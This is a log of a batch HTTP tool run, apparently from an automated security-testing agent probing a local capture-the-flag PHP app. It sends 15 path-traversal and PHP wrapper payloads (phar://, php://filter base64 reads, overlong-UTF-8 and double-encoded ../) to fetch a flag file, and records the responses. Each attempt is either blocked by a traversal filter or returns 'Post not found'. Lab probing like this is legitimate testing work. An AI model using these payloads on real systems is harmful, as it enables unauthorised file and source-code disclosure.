# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-8
- **Identifier**: phar_protocol_deep_probe
- **Call ID**: 3Ifj8oQUgJOYWIDrgAADM2qZYGU

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 8
delay-seconds: 0
https: auto
max-body-size: 512
method: GET
packet: |-
    GET {{PATH}} HTTP/1.1
    Host: 127.0.0.1:32798
    User-Agent: Mozilla/5.0
    Connection: close
paths: |-
    /post.php?id=phar://test.phar/test
    /post.php?id=phar://EternalBlue/test
    /post.php?id=php://filter/convert.base64-encode/resource=EternalBlue
    /post.php?id=php://filter/read=convert.base64-encode/resource=EternalBlue.php
    /post.php?id=php://filter/convert.base64-encode/resource=../index
    /post.php?id=%2e%2e/%2e%2e/%2e%2e/flag
    /post.php?id=..%c0%af..%c0%af..%c0%afflag
    /post.php?id=%c0%ae%c0%ae/%c0%ae%c0%ae/flag
    /post.php?id=..%252f..%252f..%252fflag
    /post.php?id=%2e%2e%5c%2e%2e%5c%2e%2e%5cflag
    /post.php?id=EternalBlue/
    /post.php?id=EternalBlue%2f
    /post.php?id=phar://EternalBlue.php/test
    /post.php?id=..%09..%09..%09flag
    /post.php?id=....%09//....%09//flag
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 15
[info] Concurrency: 8, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [8/15] /post.php?id=%c0%ae%c0%ae/%c0%ae%c0%ae/flag -> Status: 200, Size: 22 bytes
[info] [6/15] /post.php?id=%2e%2e/%2e%2e/%2e%2e/flag -> Status: 200, Size: 37 bytes
[info] [5/15] /post.php?id=php://filter/convert.base64-encode/resource=../index -> Status: 200, Size: 37 bytes
[info] [2/15] /post.php?id=phar://EternalBlue/test -> Status: 200, Size: 22 bytes
[info] [7/15] /post.php?id=..%c0%af..%c0%af..%c0%afflag -> Status: 200, Size: 37 bytes
[info] [10/15] /post.php?id=%2e%2e%5c%2e%2e%5c%2e%2e%5cflag -> Status: 200, Size: 37 bytes
[info] [3/15] /post.php?id=php://filter/convert.base64-encode/resource=EternalBlue -> Status: 200, Size: 22 bytes
[info] [4/15] /post.php?id=php://filter/read=convert.base64-encode/resource=EternalBlue.php -> Status: 200, Size: 22 bytes
[info] [1/15] /post.php?id=phar://test.phar/test -> Status: 200, Size: 22 bytes
[info] [9/15] /post.php?id=..%252f..%252f..%252fflag -> Status: 200, Size: 37 bytes
[info] [11/15] /post.php?id=EternalBlue/ -> Status: 200, Size: 22 bytes
[info] [12/15] /post.php?id=EternalBlue%2f -> Status: 200, Size: 22 bytes
[info] [13/15] /post.php?id=phar://EternalBlue.php/test -> Status: 200, Size: 22 bytes
[info] [15/15] /post.php?id=....%09//....%09//flag -> Status: 200, Size: 37 bytes
[info] [14/15] /post.php?id=..%09..%09..%09flag -> Status: 200, Size: 37 bytes
[info] === Batch Request Summary ===
[info] Total: 15, Success: 15, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2567156192.txt
[info] === Batch HTTP Request Results ===
Total Requests: 15
Successful: 15
Filtered: 0
Errors: 0

--- Request #8 ---
Path: /post.php?id=%c0%ae%c0%ae/%c0%ae%c0%ae/flag
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #6 ---
Path: /post.php?id=%2e%2e/%2e%2e/%2e%2e/flag
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!

--- Request #5 ---
Path: /post.php?id=php://filter/convert.base64-encode/resource=../index
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!

--- Request #2 ---
Path: /post.php?id=phar://EternalBlue/test
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #7 ---
Path: /post.php?id=..%c0%af..%c0%af..%c0%afflag
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!

--- Request #10 ---
Path: /post.php?id=%2e%2e%5c%2e%2e%5c%2e%2e%5cflag
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!

--- Request #3 ---
Path: /post.php?id=php://filter/convert.base64-encode/resource=EternalBlue
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #4 ---
Path: /post.php?id=php://filter/read=convert.base64-encode/resource=EternalBlue.php
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #1 ---
Path: /post.php?id=phar://test.phar/test
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #9 ---
Path: /post.php?id=..%252f..%252f..%252fflag
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!

--- Request #11 ---
Path: /post.php?id=EternalBlue/
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #12 ---
Path: /post.php?id=EternalBlue%2f
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #13 ---
Path: /post.php?id=phar://EternalBlue.php/test
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #15 ---
Path: /post.php?id=....%09//....%09//flag
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!

--- Request #14 ---
Path: /post.php?id=..%09..%09..%09flag
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:46:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 8      /post.php?id=%c0%ae%c0%ae/%c0%ae%c0%ae/flag        200      22        
[info] 6      /post.php?id=%2e%2e/%2e%2e/%2e%2e/flag             200      37        
[info] 5      /post.php?id=php://filter/convert.base64-enco...   200      37        
[info] 2      /post.php?id=phar://EternalBlue/test               200      22        
[info] 7      /post.php?id=..%c0%af..%c0%af..%c0%afflag          200      37        
[info] 10     /post.php?id=%2e%2e%5c%2e%2e%5c%2e%2e%5cflag       200      37        
[info] 3      /post.php?id=php://filter/convert.base64-enco...   200      22        
[info] 4      /post.php?id=php://filter/read=convert.base64...   200      22        
[info] 1      /post.php?id=phar://test.phar/test                 200      22        
[info] 9      /post.php?id=..%252f..%252f..%252fflag             200      37        
[info] 11     /post.php?id=EternalBlue/                          200      22        
[info] 12     /post.php?id=EternalBlue%2f                        200      22        
[info] 13     /post.php?id=phar://EternalBlue.php/test           200      22        
[info] 15     /post.php?id=....%09//....%09//flag                200      37        
[info] 14     /post.php?id=..%09..%09..%09flag                   200      37        
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
